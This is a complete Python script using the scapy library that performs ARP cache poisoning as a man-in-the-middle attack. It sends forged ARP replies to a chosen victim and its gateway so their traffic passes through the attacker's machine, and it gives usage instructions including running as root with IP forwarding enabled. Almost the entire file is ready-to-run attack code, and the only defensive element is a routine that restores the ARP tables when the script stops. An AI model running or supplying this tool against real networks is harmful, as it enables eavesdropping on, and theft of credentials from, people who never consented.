#!/usr/bin/env python3
"""
ARP Spoofer
===========
Performs a Man-in-the-Middle (MITM) attack using ARP cache poisoning.
Tricks the target into sending traffic to the attacker's machine,
and tricks the gateway into doing the same — routing ALL traffic through us.

Usage:
    python arp_spoof.py -t 192.168.1.5 -g 192.168.1.1

Requirements:
    pip install scapy
    Must be run as root (sudo)
    Enable IP forwarding first:
        echo 1 > /proc/sys/net/ipv4/ip_forward
"""

import scapy.all as scapy
import time
import argparse
import sys


def get_arguments():
    parser = argparse.ArgumentParser(description="ARP Spoofer — MITM Attack")
    parser.add_argument("-t", "--target", dest="target_ip", required=True,
                        help="Target IP address (victim)")
    parser.add_argument("-g", "--gateway", dest="gateway_ip", required=True,
                        help="Gateway IP address (router)")
    return parser.parse_args()


def get_mac(ip):
    """Send ARP request to get MAC address of an IP."""
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = scapy.srp(arp_request_broadcast, timeout=2, verbose=False)[0]
    if not answered_list:
        print(f"[!] Could not find MAC for {ip}. Is the host up?")
        sys.exit(1)
    return answered_list[0][1].hwsrc


def spoof(target_ip, spoof_ip):
    """
    Send a fake ARP reply telling target_ip that spoof_ip is at OUR MAC.
    This poisons the ARP cache of target_ip.
    """
    target_mac = get_mac(target_ip)
    # op=2 means ARP reply
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    scapy.send(packet, verbose=False)


def restore(destination_ip, source_ip):
    """
    Restore the ARP tables to their correct values when we stop.
    Sends the real MAC addresses back to both sides.
    """
    destination_mac = get_mac(destination_ip)
    source_mac = get_mac(source_ip)
    packet = scapy.ARP(
        op=2,
        pdst=destination_ip,
        hwdst=destination_mac,
        psrc=source_ip,
        hwsrc=source_mac
    )
    scapy.send(packet, count=4, verbose=False)


def main():
    args = get_arguments()
    target_ip = args.target_ip
    gateway_ip = args.gateway_ip

    print(f"[*] Starting ARP spoofing...")
    print(f"    Target:  {target_ip}")
    print(f"    Gateway: {gateway_ip}")
    print("[*] Press CTRL+C to stop and restore ARP tables\n")

    sent_packets_count = 0
    try:
        while True:
            # Tell target: gateway's IP is at our MAC
            spoof(target_ip, gateway_ip)
            # Tell gateway: target's IP is at our MAC
            spoof(gateway_ip, target_ip)
            sent_packets_count += 2
            print(f"\r[*] Packets sent: {sent_packets_count}", end="")
            time.sleep(2)

    except KeyboardInterrupt:
        print(f"\n\n[!] Detected CTRL+C — Restoring ARP tables...")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("[+] ARP tables restored. Attack stopped cleanly.")


if __name__ == "__main__":
    main()
